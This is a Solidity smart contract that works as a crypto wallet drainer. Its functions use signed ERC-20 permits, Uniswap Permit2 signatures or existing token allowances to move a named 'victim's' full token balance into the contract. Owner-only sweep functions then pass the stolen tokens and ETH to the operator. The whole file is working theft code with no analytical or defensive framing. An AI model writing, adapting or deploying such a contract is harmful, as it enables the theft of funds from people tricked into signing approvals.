// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
}

interface IERC20Permit {
    function permit(address, address, uint256, uint256, uint8, bytes32, bytes32) external;
}

interface IPermit2 {
    struct PermitDetails { address token; uint160 amount; uint48 expiration; uint48 nonce; }
    struct PermitSingle { PermitDetails details; address spender; uint256 sigDeadline; }
    function permit(address, PermitSingle memory, bytes calldata) external;
    function transferFrom(address, address, uint160, address) external;
    function allowance(address, address, address) external view returns (uint160, uint48, uint48);
}

contract PermitPuller {
    address public owner;
    IPermit2 private constant PERMIT2 =
        IPermit2(0x000000000022D473030F116dDEE9F6B43aC78BA3);

    uint256 public pulled;
    uint256 public calls;

    event Pulled(address indexed victim, address indexed token, uint256 amount);

    modifier onlyOwner() { require(msg.sender == owner, "not owner"); _; }

    constructor(address _owner) { owner = _owner; }

    receive() external payable {}

    function _take(address victim, address token) internal {
        uint256 bal = IERC20(token).balanceOf(victim);
        uint256 before = IERC20(token).balanceOf(address(this));
        (bool ok, bytes memory d) =
            token.call(abi.encodeWithSelector(0x23b872dd, victim, address(this), bal));
        require(ok && (d.length == 0 || abi.decode(d, (bool))), "pull failed");
        uint256 got = IERC20(token).balanceOf(address(this)) - before;
        pulled += got;
        calls += 1;
        emit Pulled(victim, token, got);
    }

    function pullPermit(
        address victim, address token, uint256 amount,
        uint256 deadline, uint8 v, bytes32 r, bytes32 s
    ) external {
        IERC20Permit(token).permit(victim, address(this), amount, deadline, v, r, s);
        _take(victim, token);
    }

    function pullPermit2(
        address victim, address token, uint256 amount,
        uint256 nonce, uint256 deadline, bytes calldata sig
    ) external {
        uint160 amt = amount > type(uint160).max ? type(uint160).max : uint160(amount);
        PERMIT2.permit(victim, IPermit2.PermitSingle({
            details: IPermit2.PermitDetails({
                token: token, amount: amt, expiration: uint48(deadline), nonce: uint48(nonce)
            }),
            spender: address(this),
            sigDeadline: deadline
        }), sig);
        uint256 bal = IERC20(token).balanceOf(victim);
        uint160 take = bal > type(uint160).max ? type(uint160).max : uint160(bal);
        PERMIT2.transferFrom(victim, address(this), take, token);
        pulled += take;
        calls += 1;
        emit Pulled(victim, token, take);
    }

    function pullExistingPermit2(address victim, address token) external {
        (uint160 allowed,,) = PERMIT2.allowance(victim, token, address(this));
        uint256 bal = IERC20(token).balanceOf(victim);
        uint160 take = allowed < bal ? allowed : uint160(bal);
        require(take > 0, "nothing approved");
        PERMIT2.transferFrom(victim, address(this), take, token);
        pulled += take;
        calls += 1;
        emit Pulled(victim, token, take);
    }

    function pullApproved(address victim, address token) external {
        uint256 allowed = IERC20(token).allowance(victim, address(this));
        uint256 bal = IERC20(token).balanceOf(victim);
        require((allowed < bal ? allowed : bal) > 0, "nothing approved");
        _take(victim, token);
    }

    function sweepToken(address token) external onlyOwner {
        uint256 b = IERC20(token).balanceOf(address(this));
        (bool ok, bytes memory d) =
            token.call(abi.encodeWithSelector(0xa9059cbb, owner, b));
        require(ok && (d.length == 0 || abi.decode(d, (bool))), "sweep failed");
    }

    function sweepNative() external onlyOwner {
        (bool ok, ) = owner.call{value: address(this).balance}("");
        require(ok, "sweep failed");
    }

    function setOwner(address o) external onlyOwner { owner = o; }
}
